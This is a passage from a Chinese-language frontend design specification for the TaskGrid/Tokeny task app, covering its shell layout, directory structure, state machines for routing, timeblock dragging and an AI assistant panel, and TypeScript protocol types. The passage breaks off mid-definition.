# D07 · 前端三页 Tokeny 同构壳层、四视图操作台与 15m 时间块交互协议详细设计

| 文档属性 | 内容 |
| :--- | :--- |
| **文档编号** | `TKG-DETAIL-D07` |
| **版本号** | `v1.1.0` |
| **状态** | Phase 2 详细设计 R-P2 收口冻结基线（可直接按图施工） |
| **所属模块短名** | `UI` |
| **代码仓库路径** | `web/src/*`（生产构建产物静态内嵌至 `cmd/taskgrid/webui`，首屏 Gzip `≤ 210 KB`） |
| **唯一归属物理表** | **0 张后端物理表**（严格遵循《03-技术方案》§5；浏览器本地缓存统一按 `tkg:u:${userId}:*` 命名空间物理隔离） |
| **强制样式基座** | 原样复制 `tokeny-shell.css` 至 `web/src/tokeny-shell.css`，在 `web/src/main.tsx` **第 1 行**原样引入 |
| **关联上游依据** | `《02-系统设计》§1 (R1/R2/R3/R5/R6/R7/R8), §3.2, §6 (D2/D3/D6/D10)` · `《03-技术方案 (v1.1.0)》§2, §3, §4.1–§4.5, §5` · `《05-SaaS商业模式与多租户架构方案》§3, §4, §5` · `tokeny-saas-ui-design-system.md` · `tokeny-shell.css` |
| **关联兄弟文档** | `D01`（`/api/v1/auth/bootstrap` / CSRF / SSO / `tkg_cfm_`） · `D02`（双空间任务 / `publish-to-team` / 16 套 SOP 模板） · `D03`（同构 DFA 快录词法 / `15m` 时间块 `PATCH`） · `D04`（列式紧凑快照 / 十进制 HLC / 服务端因果撤销栈 / WS 增量帧） · `D05`（序格双向桥只读状态） · `D06`（4 大 AI 流式工作流 / `/api/v1/ai/quota` / `402` 积分 / `Dry-Run` 提案） · `D08`（配额水位 / 离职交接向导） |

### 版本修订台账

| 版本 | 日期 | 作者 | 修订摘要 |
| :--- | :--- | :--- | :--- |
| `v1.0.0` | 2026-12-11 | 架构组主笔工程师 4 | 初版工业级基线：锁死 `tokeny-shell.css` 三页亮色路由（`64/56/48/28/240/380/32px`）、九宫格矩阵、操作台单返回按钮与 9 控件上限、前端同构 `< 1 ms` 快录染色、`15m` 时间轴 `8px` 防误触拖拽磁吸与单步 `Ctrl+Z` 合并、`402` 琥珀色充值闭环、`@sso.tokeny.local` 脱敏及全站 0 技术黑话规范。 |
| `v1.1.0` | 2026-12-11 | 架构组主笔工程师 4 | **R-P2 五路红队外科手术收口**：① 五大协议逐字节对齐 `D01/D02/D03/D04/D06`（`GET /api/v1/auth/bootstrap` + `X-CSRF-Token`、列式快照 `strings[]/teamRev/serverHlc` 与十进制 64-bit `BigInt(hlcStr)` + 11 短键、`PATCH .../timeblocks/{blockId}` + 周视图跨日 `clientX` + 待排池新建 `POST` + `viewer` 禁拖、`GET /api/v1/ai/quota` + 4 大独立 AI 流式端点、服务端因果安全 `/history/undo|redo` + `/sync/mutations` + `publish-to-team`）；② 补齐 `tokeny-shell.css` 全量容器与子类、展开 `SsoLoginGate` `440px` 契约、修复 `1280×720` 顶栏 CJK 宽度预算至 `≤ 1190px`；③ 16 套 SOP 模板 100% 同源对齐 `D02` §4.3、`quickLexer.ts` 100% 同构对齐 `D03`（`!紧急 -> p2`、`1440m`、中文无空格最长前缀）、四视图全虚拟化、`402` 保留截图草稿与 `visibilitychange` 自动恢复、深链白名单与禁外部图片 Markdown CSP、锁死反冗余铁律 4 单一业务面板组件复用。 |

### 本文归属的跨文档契约声明
1. **壳层几何尺寸与标准 `.tk-*` 类唯一权威契约**：本文件锁死 `/` (`LandingPage`)、`/workspace` (`WorkspacePage`，兼容 `/projects` 无缝 `replace` 重定向) 与 `/editor` (`/editor/:scopeId`, `EditorPage`) 三级页面的完整 DOM 层级、标准 `.tk-*` 类名（严禁臆造 `tokeny-shell.css` 中未定义的弹窗体非标类名）、槽位顺序与像素高度（`64px` / `56px` / `48px` 顶栏、`240px` 工作台左栏、`40px` 工作台左底栏、`380px` 右侧无遮罩停靠 AI 面板、`28px` 操作台底栏、`32px` 积分与用户胶囊），且在 `1440×900` 与 `1280×720` 双视口下顶栏总内容宽恒 `≤ 1190px` 零溢出。
2. **前后端零方言协议、十进制 HLC 与隐私投影契约**：前端所有状态枚举与《03》§4.1 100% 同源；所有 64-bit HLC 水位（含 `serverHlc`、`hlcStr`、`clientHlc`、`forwardHlcStr`）统一采用**十进制整数字符串**传输并以原生 `BigInt(hlcStr)` 比较运算，字段级 HLC 严格对齐 11 短键（`ti,st,pr,ls,as,es,pd,du,pg,br,nt`）；跨区将 `private` 任务公开至 `team` 清单强制弹窗确认并调用专用 `POST .../publish-to-team`。
3. **三模运行时 UI 裁剪与反冗余同源契约**：前端启动依据 `GET /api/v1/auth/bootstrap` 下发的 `mode`、`ssoEnabled` 与 `csrfToken` 执行环境裁剪与全写接口 `X-CSRF-Token` 注入；`cloud` 模式下物理卸载 BYOK 配置、本地 SQLite 路径、`127.0.0.1` 探测、本地密码邀请及页脚 `Apache-2.0 (No-SaaS)` 角标；`/editor` `工具 ▾` 唤起的管理面板与 `/workspace` 独立栏目 100% 挂载同一业务组件。

---

## 1. 范围与职责

### 1.1 分阶段交付能力矩阵

| 里程碑 | 核心前端交付能力 | 验收基线 |
| :---: | :--- | :--- |
| **M1** | `web/` Vite + React 19 + TypeScript 5.8 严格模式骨架、`main.tsx` 首行引入 `tokeny-shell.css`、`GET /api/v1/auth/bootstrap` 自举与 `X-CSRF-Token` 拦截器、`TokenyLogoMark`（`useId()` 渐变隔离）、`TokenyAppSwitcher`、`SsoLoginGate`、`formatDisplayEmail` 与 `tkg:u:${userId}:*` 存储封装。 | `pnpm --dir web run typecheck` 0 错误；首包无第三方重型 UI 组件库依赖。 |
| **M2** | `D04` 列式快照解包归一化 Store（十进制 `BigInt` HLC + 11 短键）、对接 `/history/undo|redo` 因果安全撤销栈与 `/sync/mutations` 离线重放、WebSocket 断线重连与增量补帧、右侧 `380px` `Tokeny AI 助手` 4 大工作流 SSE 流式渲染、`402` 保留截图草稿充值闭环与 `L2` `Dry-Run` 提案核销卡。 | 模拟 `402` 100% 弹出充值卡且截图草稿零丢失；`2,000` 任务快照解包 `< 12 ms`。 |
| **M3** | `/` 宣传页（零跑分角标、实时可交互双语快录与 `15m` 时间块预览 Hero）、`/workspace` 首屏直达工作台、`/editor` 四视图全虚拟化操作台、Pointer Events `15m` 磁吸拖拽（含跨日水平列命中、待排池拖入新建、`viewer` 只读禁拖）、番茄专注胶囊、16 套同源 `D02` 0 黑话本土 SOP 模板预览与套用。 | `1440×900` 与 `1280×720` 双视口顶栏 `≤ 1190px` 零横向溢出；连续拖拽稳定 `60 FPS`。 |
| **M4** | 真机 DOM 几何像素断言测试、全仓 UI 与种子文案 0 黑话正则门禁扫描、深链 `?workspaceId=&proposalId=` 定位与 CSP 防数据外带验收、投屏隐私打码模式走查。 | 通过 Gate R-P3B 与 Gate 3 全部自动化视觉与交互断言。 |

### 1.2 前端源码目录结构（`web/src/`）

```text
web/src/
├── tokeny-shell.css              # [锁死] 原样复制自规范资产，严禁删改标准 .tk-* 几何属性或臆造非标 .tk-* 类
├── app.css                       # 业务舞台样式（15m 时间网格、四象限、看板、快录染色胶囊、1280px 紧凑自适应）
├── main.tsx                      # 首行 import './tokeny-shell.css'，挂载根节点与全局错误边界
├── types/
│   ├── protocol.ts               # 与《03》§4 及 D01~D08 100% 对齐的冻结枚举、十进制 HLC、列式快照与提案 DTO
│   └── store.ts                  # 前端归一化 ViewModel、扁平虚拟行、拖拽会话、因果撤销句柄与本地偏好类型
├── shell/
│   ├── TokenyLogoMark.tsx        # 官方 T✦ 矢量标识（React.useId() 隔离 linearGradient）
│   ├── TokenyAppSwitcher.tsx     # 九宫格云服务矩阵切换器（高亮「事格 TaskGrid」当前态）
│   ├── TokenyCreditsPill.tsx     # 32px 常驻积分胶囊（.tk-credits-label/.tk-credits-val/.tk-credits-refresh 等完整子类）
│   ├── TokenyUserMenu.tsx        # 32px 单一用户头像胶囊（.tk-user-avatar + max-width:88px 昵称省略 + formatDisplayEmail）
│   ├── TokenyAiPanel.tsx         # 380px 右侧无遮罩停靠式 AI 助手面板（4 大流式工作流 + 402 保留草稿卡 + 提案审阅卡）
│   ├── TokenyModal.tsx           # 统一清爽白底头部弹窗壳层（严格 .tk-modal-backdrop > .tk-modal-card > .tk-modal-hdr）
│   └── SsoLoginGate.tsx          # 居中 max-w-[440px] 16px 圆角白卡 Tokeny 统一账号一键登录门禁
├── panels/                       # [反冗余铁律 4：/workspace 栏目与 /editor「工具 ▾」弹窗 100% 同源共享面板组件]
│   ├── PhaseGridBridgePanel.tsx  # 序格数据联通、增量同步与 D09 工时草稿推送共用面板
│   ├── SopTemplateCatalogPanel.tsx # 16 套内置 SOP 模板浏览与一键实例化共用面板
│   ├── IcalAndApiKeyPanel.tsx    # 只读 .ics 日历订阅链接与 Scoped tkg_key_... 密钥管理共用面板
│   └── WorkspaceGovernancePanel.tsx # 空间成员、配额水位、团队忙闲查找与企业版离职交接向导共用面板
├── pages/
│   ├── LandingPage.tsx           # / 宣传页（64px .tk-lp-header + 零跑分交互快录/15m 预览 Hero + 4 列 .tk-lp-footer）
│   ├── WorkspacePage.tsx         # /workspace 工作台（.tk-ws-shell > 240px .tk-ws-rail + 56px .tk-ws-topbar + 首屏直达区）
│   └── EditorPage.tsx            # /editor & /editor/:scopeId 四视图操作台（48px 顶栏 + 28px 底栏 + 深链提案自动聚焦）
├── views/
│   ├── TimeboxDayWeekView.tsx    # 视图 1：今日/周 15m 时间块排程视图（左侧 >80 虚拟化待排池 + 右侧 96 槽跨日网格）
│   ├── ListTriageView.tsx        # 视图 2：清单与团队分诊视图（任务行 + 展开 Checklist 子行扁平同高虚拟滚动防重叠）
│   ├── EisenhowerMatrixView.tsx  # 视图 3：P0-P3 四象限拖拽矩阵（单象限 >80 条自动启用定高虚拟滚动窗口）
│   └── KanbanFlowView.tsx        # 视图 4：敏捷 5 执行列看板流（单泳道 >80 条自动启用定高虚拟滚动窗口）
├── interaction/
│   ├── quickLexer.ts             # 与 D03 100% 同构的零回溯 DFA 双语快录词法器（< 1ms 实时胶囊染色）
│   ├── QuickCaptureBar.tsx       # 镜像高亮层 + 原生受控输入快录框组件
│   ├── useTimeboxPointerDrag.ts  # 8px 阈值拖拽、周视图跨日列命中、待排池新建、viewer 只读禁拖与单步历史合并
│   ├── overlapLayout.ts          # O(K log K) 冲突时间块连通簇并列分栏算法
│   ├── FocusPomodoroBar.tsx      # 舞台内嵌式番茄专注计时控制条（零右下角悬浮球冗余）
│   └── TaskContextMenu.tsx       # 右键快捷上下文菜单与序格只读任务保护守卫
├── store/
│   ├── workspaceStore.ts         # 外部订阅归一化内存 Store（useSyncExternalStore 细粒度按 ID 订阅）
│   ├── undoManager.ts            # 对接 D04 /history/undo|redo 因果安全撤销控制器（绑定十进制 forwardHlcStr）
│   └── userScopedStorage.ts      # 强制 tkg:u:${userId}:* 命名空间的 localStorage 安全读写器
├── transport/
│   ├── apiClient.ts              # 内存 csrfToken -> X-CSRF-Token 自动注入、X-Idempotency-Key、401/402/428 拦截器
│   ├── sseStream.ts              # POST + Accept:text/event-stream 流式解析器（对接 D06 4 大工作流端点）
│   └── wsSyncClient.ts           # /ws/v1/workspaces/:id?sinceRev= 指数退避重连、/sync/mutations 重放与 4401/4403 驱逐
└── utils/
    ├── accountFormat.ts          # formatDisplayEmail 过滤 @sso.tokeny.local
    ├── safeMarkdown.ts           # 零 HTML、限 http/https/mailto 协议、物理禁用外部图片 ![...] 防外带的净室渲染器
    └── runtimeGuard.ts           # cloud / standalone / enterprise 三模 UI 特性裁剪与安全 next 参数白名单校验器
```

### 1.3 明确的非目标与跨模块职责切分
- **不做第三方重型日历/表格商业包封装**：严禁引入 `@fullcalendar/*`、`dhtmlx-*`、`ag-grid` 或 `monaco-editor`，确保许可证 100% 纯净且前端 Gzip 总包 `≤ 210 KB`。
- **不做多级 WBS 甘特图与关键路径拓扑连线编辑**：任务拆解在 UI 上严格限制为「任务 → 扁平微步检查项」两层；复杂多阶段项目排期通过 `工具 ▾ → 序格同步与工时草稿推送 → 推送至序格立项`（调用 `D02` `POST .../lists/{listId}/phasegrid-export-pack`）一键导流 `https://phasegrid.tokeny-ai.com`。
- **不存储与不接触后端托管网关密钥**：前端永不接收、不缓存 Tokeny `tk_...` 密钥；`csrfToken` 仅驻留 JS 内存闭包，绝不落盘 `localStorage`。
- **后端职责归属边界**：`/api/v1/auth/bootstrap`、CSRF 校验与 SSO `code` 兑换归属 `D01`；任务持久化、`publish-to-team` 与 16 套模板种子归属 `D02`；服务端快录/调休/排块核归属 `D03`；列式快照编码、服务端 Per-User 因果撤销栈与纯 Go PDF 直出归属 `D04`；序格双向同步归属 `D05`；4 大 AI 工作流与 `/mcp` 归属 `D06`；配额守卫、离职原子过户与不可变审计链归属 `D08`。

---

## 2. 需求追踪（Traceability Matrix）

| 需求来源 | 核心约束与指标要求 | 本文落点章节 |
| :--- | :--- | :--- |
| **`R1` & 《03》§3** | 前端生产构建静态包嵌入后助力总二进制 `≤ 19.0 MiB`（前端首屏 Gzip `≤ 210 KB`），全量 NPM 依赖仅限 `MIT / Apache-2.0 / BSD / ISC`。 | §1.2, §9.1 |
| **`R2` & `D3` & `D03` §6.1** | 前后端 100% 同构零回溯 DFA 双语快录词法器（`!紧急 -> p2`、耗时 `5..1440m`、中文无空格日期前缀最长匹配、引导符词首边界），敲击实时染色 `< 1 ms`。 | §5.1.4, §6.1, §10 (`T-04`, `C-06`) |
| **`R3` & `D2` & `D6` & `D03` §5.1** | 每日 `96` 个 `15m` 整数槽（`0..95`），自研 Pointer Events 时间轴支持待办池拖入新建（`POST`）、跨日水平移动与边缘拉伸（`PATCH`）、`viewer` 只读禁拖及冲突分栏。 | §3.2.2, §4.2, §5.2.3, §6.2, §10 (`T-05`, `T-06`) |
| **`R5` & 《02》§3.2** | 序格关联叶任务宏观字段（WBS 面包屑、序格计划起止日、`remoteIsCritical`）UI 只读锁定；远端“叶升父”或项目归档自动禁用状态改写并给出温和引导；本地私密微步骤不污染序格。 | §5.2.6, §6.4, §8.1 |
| **`R6` & `D04` §5.1** | 零 Chrome 触发服务端矢量 PDF 手账/周报下载；逐字节对齐解包 `D04` 字符串驻留列式快照（`strings[]` + 十进制 `serverHlc` + 11 字段短键，`2,000` 任务 Gzip `≤ 25 KB`），四视图 `> 80` 条全虚拟化。 | §4.2, §5.2.2, §6.4, §9.1 |
| **`R7` & 《03》§4.1–§4.3** | 全写请求自动注入 `X-CSRF-Token`；个人私密保险箱（`private`）与团队空间（`team`）视觉隔离；`private -> team` 强制确认并走 `POST .../publish-to-team`；提案 Markdown 禁外部图片防外带。 | §5.2.1, §5.2.5, §7.1, §10 (`X-06`, `X-07`) |
| **`R8` & `Tokeny UI 规范`** | 原样引入 `tokeny-shell.css` 全套标准容器类；`/` (`64px`) → `/workspace` (`240px`+`56px`+`40px`) → `/editor` (`48px`+`380px`+`28px`) 像素级同构；`1280×720` 顶栏 `≤ 1190px` 零溢出；单一 `.tk-back-ws-btn`；`402` 保留截图草稿充值闭环；`L2` 提案深链聚焦与人类核销。 | §3.2.3, §5.1, §6.4, §10 (`T-01`..`T-03`, `T-08`, `X-04`, `X-08`) |
| **`Tokeny UI 规范 §五/§六` & `D02` §4.3** | `@sso.tokeny.local` 100% 展示为 `Tokeny 统一账号`；`localStorage` 按 `tkg:u:${userId}:*` 隔离；`cloud` 模式 0 BYOK / 0 SQLite / 0 `Apache-2.0 (No-SaaS)` 角标；`/workspace` 与 `/editor` `工具 ▾` 共享同一面板组件（铁律 4）；16 套模板与 `D02` 100% 同名且全站 **0 技术黑话、0 跑分角标**。 | §1.2, §4.3, §6.3, §7.2, §10 (`T-10`, `X-01`..`X-05`) |

---

## 3. 领域模型与状态机

### 3.1 前端客户端状态领域模型（`erDiagram`）

```mermaid
erDiagram
    BOOTSTRAP_RUNTIME ||--|| CLIENT_AUTH_SESSION : configures_csrf_and_mode
    CLIENT_AUTH_SESSION ||--o{ USER_SCOPED_LOCAL_STORAGE : isolates_by_user_id
    CLIENT_AUTH_SESSION ||--|| NORMALIZED_WORKSPACE_STORE : hydrates_columnar_snapshot

    NORMALIZED_WORKSPACE_STORE ||--o{ LIST_VM : indexes
    NORMALIZED_WORKSPACE_STORE ||--o{ TASK_VM : normalizes_with_decimal_hlc
    NORMALIZED_WORKSPACE_STORE ||--o{ DAY_TIMEBLOCK_BUCKET : partitions_by_ymd
    NORMALIZED_WORKSPACE_STORE ||--|| CAUSAL_UNDO_CONTROLLER : syncs_server_undo_stack
    NORMALIZED_WORKSPACE_STORE ||--o| ACTIVE_FOCUS_SESSION : runs_timer

    TASK_VM ||--o{ CHECKLIST_ITEM_VM : flattens_virtual_rows
    TASK_VM ||--o| PHASEGRID_LINK_BADGE_VM : projects_readonly
    DAY_TIMEBLOCK_BUCKET ||--o{ TIMEBLOCK_VM : positions_slots

    EDITOR_SHELL_STATE ||--|| POINTER_DRAG_CONTROLLER : manages_day_and_week_gesture
    EDITOR_SHELL_STATE ||--|| AI_COPILOT_PANEL_STATE : docks_right_380px
    AI_COPILOT_PANEL_STATE ||--o{ DRY_RUN_PROPOSAL_CARD : stages_for_human_session
```

| 前端状态实体 | 驻留位置 | 生命周期与核心不变量 |
| :--- | :--- | :--- |
| **`BootstrapRuntime`** | 内存只读闭包 | 启动时由 `GET /api/v1/auth/bootstrap` 注入，内存持有 `csrfToken`、锁死 `mode` (`standalone \| cloud \| enterprise`)、`ssoEnabled`、`managedAiOnly` 与统一充值地址 `https://tokeny-ai.com/membership`。 |
| **`NormalizedWorkspaceStore`** | 内存响应式仓库 | 解包自 `D04` 列式快照，以实体 ID 扁平存储 `listsById`、`tasksById`、`timeblocksByDay`；十进制 64-bit HLC 统一用 `BigInt` 推进；四视图共享同一内存真值，切换视图零重拉。 |
| **`PointerDragController`** | 瞬态交互内存 | 覆盖待排池拖入新建、已有块同日/周视图跨日列移动、上下边缘调时长；`role === 'viewer'` 或 `isLocked === true` 物理禁拖；`< 8px` 不劫持滚动，`pointerup` 前零后端请求。 |
| **`CausalUndoController`** | 内存句柄 + `D04` 栈 | 维护最近 `50` 步操作标签与服务端 `forwardHlcStr` 游标，按 `Ctrl+Z` / `Ctrl+Shift+Z` 调用 `POST /history/undo` 与 `/history/redo`，遇他人并发更新返 `409` 时保护最新真值不盲目踩踏。 |
| **`AiCopilotPanelState`** | 右侧 `380px` 面板状态 | 管理模型选择、`/api/v1/ai/quota` 实时积分、4 大 AI 工作流 SSE 流、保留文字与截图草稿的 `402` 琥珀色充值卡（含 `visibilitychange` 归来自动刷新恢复）及 `L2` `Dry-Run` 提案审阅卡。 |
| **`UserScopedLocalStorage`** | `window.localStorage` | 所有键强制以 `tkg:u:${userId}:` 开头，仅存视图偏好、面板折叠态、未提交快录文本草稿与番茄钟恢复锚点，**零 `csrfToken`、零网关密钥、零截图二进制留存**。 |

### 3.2 核心前端交互与生命周期状态机

#### 3.2.1 三页同构路由、深链提案定位与 SSO 登录门禁状态机

```mermaid
stateDiagram-v2
    state "宣传页 / (LandingPage 64px Header)" as Landing
    state "自举鉴权守卫 (GET /api/v1/auth/bootstrap)" as Guard
    state "统一 SSO 登录门禁 (SsoLoginGate 440px Card)" as SsoGate
    state "工作台 /workspace (240px Rail + 56px Topbar)" as Workspace
    state "四视图操作台 /editor/:scopeId (48px Topbar + 380px AI + 28px Footer)" as Editor

    [*] --> Landing : 访问根路径 /
    [*] --> Guard : 访问 /workspace 或 /projects 或 /editor(?workspaceId=&proposalId=)
    Landing --> Guard : 点击 进入工作台 或 套用行业模板 (?tpl=tpl_...)
    Guard --> Workspace : 已登录会话 或 standalone 免登体验态 (/projects 自动 replace 为 /workspace)
    Guard --> Editor : URL 含合法白名单深链 /editor?workspaceId=...&proposalId=... (自动展开右侧 AI 面板定位提案)
    Guard --> SsoGate : cloud 模式未登录 或 会话 401 过期 (保留过滤后的站内安全 next)
    SsoGate --> Guard : Tokeny SSO 授权回调种下 __Host-tkg_session 后 302 回站内 next
    Workspace --> Editor : 点击任意行动空间 / 清单 / 序格联通视图
    Editor --> Workspace : 点击顶栏单一 .tk-back-ws-btn (工作台)
    Workspace --> Landing : 点击左上 TokenyLogoMark 或左下 产品首页
    Editor --> SsoGate : 收到 HTTP 401 或 WS 4401 会话失效
    Editor --> Workspace : 收到 WS 4403 空间成员权限变更/离职移出
```

#### 3.2.2 `15m` 时间块跨日/新建 Pointer 拖拽、磁吸与单步撤销合并状态机

```mermaid
stateDiagram-v2
    state "空闲态 (Idle)" as Idle
    state "按下待判定 (PressPending < 8px)" as Pending
    state "已有块磁吸平移/跨日列 (DraggingMove 15m & CrossDay)" as Moving
    state "待排池拖入时间轴新建 (DraggingCreateFromPool)" as Creating
    state "上下边缘调时长 (ResizingEdge >= 15m)" as Resizing
    state "松手单次提交 (DropCommitting PATCH or POST)" as Committing
    state "回滚恢复 (RevertedOnCancelOrError)" as Reverted

    Idle --> Pending : pointerdown 且 currentRole != viewer 且 !isLocked
    Pending --> Idle : pointerup (< 8px 视为普通点击打开任务内联详情)
    Pending --> Moving : 位移 >= 8px (命中已有时间块主体 setPointerCapture)
    Pending --> Creating : 位移 >= 8px (命中左侧待排任务卡 setPointerCapture)
    Pending --> Resizing : 位移 >= 8px (命中已有时间块上下 6px 拉伸热区)
    Moving --> Moving : pointermove (rAF 映射 clientX->targetDayYmd + clientY->15m 槽 + 分栏预览)
    Creating --> Creating : pointermove (rAF 跨入右侧日期列渲染默认时长幽灵块预览)
    Resizing --> Resizing : pointermove (rAF 钳制最小 1 槽 15m / 最大至 96 槽)
    Moving --> Reverted : 按下 Escape 或 pointercancel
    Creating --> Reverted : 按下 Escape 或 未落入有效日期列松手
    Resizing --> Reverted : 按下 Escape 或 pointercancel
    Moving --> Committing : pointerup (dayYmd 或 startTick 实质改变 -> PATCH .../timeblocks/:id)
    Resizing --> Committing : pointerup (startTick 或 endTick 实质改变 -> PATCH .../timeblocks/:id)
    Creating --> Committing : pointerup (落入有效日期列 -> POST .../timeblocks)
    Moving --> Idle : pointerup (日期与刻度均未变)
    Resizing --> Idle : pointerup (刻度未变)
    Committing --> Idle : 200/201 返回服务端 forwardHlcStr -> 记录 1 步因果撤销句柄
    Committing --> Reverted : 403 / 409 / 429 瞬时恢复原快照并展示业务提示
    Reverted --> Idle : 释放捕获恢复干净态
```

#### 3.2.3 右侧 `380px` `Tokeny AI 助手`、`402` 草稿无损闭环与 `L2` 提案核销状态机

```mermaid
stateDiagram-v2
    state "就绪待命 (Ready)" as Ready
    state "4 大工作流 SSE 推理中 (StreamingWorkflow)" as Streaming
    state "402 积分不足保留草稿态 (Credits402DraftPreserved)" as Locked402
    state "Dry-Run 提案待人类核销 (ProposalPending)" as Proposal
    state "提案核销写入中 (ApplyingL2)" as Applying

    Ready --> Streaming : 发送至 /ai/{chaos-extract|auto-timebox|micro-breakdown|eod-reconcile}
    Ready --> Locked402 : cloud 模式已知积分 <= 0 主动展示琥珀色充值卡 (保留草稿与截图)
    Streaming --> Locked402 : HTTP 402 或 SSE event=error (TKG_AI_INSUFFICIENT_CREDITS, 严禁 revoke 截图预览!)
    Locked402 --> Ready : 点击 已充值刷新积分 或 标签页 visibilitychange 归来重查 /api/v1/ai/quota > 0
    Streaming --> Proposal : 收到 SSE event=proposal (仅成功后释放已上传截图 Blob URL)
    Streaming --> Ready : 收到 event=done 或用户主动中止
    Proposal --> Applying : 人类点击 确认应用 (user_session + X-CSRF-Token -> POST .../proposals/:id/apply)
    Proposal --> Ready : 人类点击 放弃提案 (POST .../proposals/:id/reject)
    Applying --> Ready : 200 落盘成功 -> 刷新 Store 并绑定服务端 CompoundUndoStep 供 Ctrl+Z 一键整批回退
    Applying --> Proposal : 瞬时网络错误 -> 保持卡片可重试
```

### 3.3 前端关键状态转换约束矩阵

| 当前状态 | 触发动作 | 守卫条件 | 目标状态 | 拦截行为与 UI 表现 |
| :--- | :--- | :--- | :--- | :--- |
| `Editor (任意视图)` | 只读访客尝试拖拽时间块或任务卡 | `workspaceRole === 'viewer'` | `Idle`（硬短路） | 鼠标呈默认指针不渲染抓手态，`pointerdown` 零拖拽激活，严禁产生前端假乐观位移后再报 `403`。 |
| `Editor (清单/矩阵/看板)` | 将 `visibility='private'` 任务移入 `team` 清单 | 跨可见性边界 (`private -> team`) | `ConfirmVisibilityModal` | **严禁静默公开隐私**！弹出 `.tk-modal-backdrop > .tk-modal-card` 确认框；确认后必须调用专用 **`POST .../tasks/{taskId}/publish-to-team`**，取消则瞬时归位。 |
| `Editor (任意视图)` | 勾选或改写关联序格任务状态 | `remoteReadonlyState !== 'none'`（如 `remote_summary_readonly`） | 保持原态（硬拦截） | 复选框呈只读锁态，轻提示：“该任务在序格中已转为父级汇总或已结项归档，仅供只读参考”，零无效网络请求。 |
| `PointerDrag (Moving)` | 周视图横向跨 2 天并纵向跨 12 个 `15m` 槽后松手 | `dayYmd !== origDayYmd \|\| startTick !== origStartTick` | `Committing -> Idle` | 拖拽途中 **0 次 API 请求、0 条中间 Undo 记录**；松手瞬间仅发送 **1 次** `PATCH .../timeblocks/{blockId}`（带 `X-CSRF-Token` 与 `X-Idempotency-Key`）。 |
| `AI Panel (Streaming)` | 粘贴 2 张会议截图发送后收到 HTTP `402` | `error.code === 'TKG_AI_INSUFFICIENT_CREDITS'` | `Locked402` | **严禁静默降级假离线回答，且严禁 `revokeObjectURL` 销毁用户已粘贴的截图草稿**！展开琥珀色充值卡（`https://tokeny-ai.com/membership`），充值切回标签页自动检测余额恢复后可原样一键重发。 |
| `AI Panel / DeepLink` | 外部 `/mcp` 推送新提案或用户打开 `?proposalId=prp_...` | `proposal.status === 'pending'` | `ProposalPending` | **仅在顶栏既有 `AI 助手` 按钮（`.tk-ai-trigger-btn`）内部右上角点缀 `6×6px` 圆点**（绝不在 `48px` 顶栏新增第 10 个裸露控件！），展开 `.tk-ai-panel` 滚动聚焦该提案卡待人类核销。 |
| `Editor (Undo)` | 按 `Ctrl+Z` 但该字段刚被同事或序格同步改写 | `/history/undo` 返回 `409 TKG_COLLAB_UNDO_STALE_CONFLICT` | `Idle` | 不覆盖他人最新数据，自动应用响应附带的最新实体状态并温和提示“该项刚被协作成员更新，已跳过过期撤销”。 |

---

## 4. 数据与存储设计

### 4.1 零后端物理表声明
依据《03-技术方案》§5 模块归属总表，`D07`（`UI` 模块）**唯一归属后端数据库物理表数量为 0**。前端不直连任何 SQL 引擎，所有持久化真值通过 REST / SSE / WebSocket 与后端交互。

### 4.2 前端归一化内存 Store 与十进制 HLC / 列式解包 Schema（TypeScript 精确契约）

严格对齐 `D04` §5.1.2 字符串驻留列式快照与字段级三路合并契约：
1. **十进制 64-bit HLC 字符串（`DecimalHlcStr`）**：所有 HLC 时间戳在 JSON 中以十进制无符号/正 64 位整数字符串（如 `"11796950819204"`）表达，前端一律通过 `BigInt(hlcStr)` 比较大小与拆解物理毫秒 `Number(BigInt(hlcStr) >> 16n)`，彻底规避 JS `Number` `2^53 - 1` 精度丢失；
2. **11 个任务同步字段短键（`TaskFieldShortKey`）**：严格锁定为 `ti` (`title`), `st` (`status`), `pr` (`priority`), `ls` (`listId`), `as` (`assigneeUserId`), `es` (`estimateMin`), `pd` (`planDayYmd`), `du` (`dueAtMs`), `pg` (`progressPct`), `br` (`blockedReason`), `nt` (`notesMd`)；
3. **单日 96 槽位 `3 × Uint32` 位图（`DayBitmap96`）**：规避 JS 位运算 32-bit 截断，与后端 Go `[2]uint64` 逐位等价。

```typescript
// web/src/types/protocol.ts & store.ts
export type Visibility = 'private' | 'team';
export type ListKind = 'inbox' | 'triage' | 'personal' | 'team';
export type TaskStatus = 'triage' | 'todo' | 'doing' | 'blocked' | 'done' | 'cancelled';
export type TaskPriority = 'p0' | 'p1' | 'p2' | 'p3';
export type BlockKind = 'task_exec' | 'fixed_event' | 'focus_buffer';
export type EditorViewMode = 'timebox' | 'list_triage' | 'matrix' | 'kanban';
export type RuntimeMode = 'standalone' | 'cloud' | 'enterprise';
export type WorkspaceRole = 'owner' | 'admin' | 'member' | 'viewer';

/** 十进制 64-bit HLC 整数字符串，如 "11796950819204"，运算统一走 BigInt(s) */
export type DecimalHlcStr = string;

/** 全局冻结 11 个任务字段级 HLC 短键 */
export type TaskFieldShortKey =
  | 'ti' // title
  | 'st' // status
  | 'pr' // priority
  | 'ls' // listId
  | 'as' // assigneeUserId
  | 'es' // estimateMin
  | 'pd' // planDayYmd
  | 'du' // dueAtMs
  | 'pg' // progressPct
  | 'br' // blockedReason
  | 'nt'; // notesMd

/** D04 GET /api/v1/workspaces/{workspaceId}/snapshot 精确线协议结构 */
export interface ColumnarWorkspaceSnapshotDTO {
  schemaVer: 1;
  workspaceId: string;
  teamRev: number;
  serverHlc: DecimalHlcStr;
  baseEpochSec: number;
  dailyCapacityMin: number;
  todayYmd: number;
  enums: {
    status: readonly TaskStatus[];
    priority: readonly TaskPriority[];
    visibility: readonly Visibility[];
    blockKind: readonly BlockKind[];
  };
  strings: readonly string[]; // strings[0] 恒为 ""
  lists: ReadonlyArray<{
    id: string;
    name: string;
    kind: ListKind;
    visibility: Visibility;
    colorHex: string;
    iconKey: string;
    sortKey: string;
  }>;
  members: ReadonlyArray<{
    userId: string;
    displayName: string;
    emailDisplay: string;
    avatarUrl: string | null;
    role: WorkspaceRole;
  }>;
  tasks: {
    columns: readonly [
      'idSuffix', 'title', 'statusIdx', 'prioIdx', 'visIdx',
      'listStrIdx', 'assigneeStrIdx', 'estMin', 'dueDeltaSec',
      'progPct', 'chkTotal', 'chkDone', 'flagsMask', 'hlcStr'
    ];
    rows: ReadonlyArray<readonly [
      string, string, number, number, number,
      number, number, number, number | null,
      number, number, number, number, DecimalHlcStr
    ]>;
  };
  timeblocks: {
    columns: readonly [
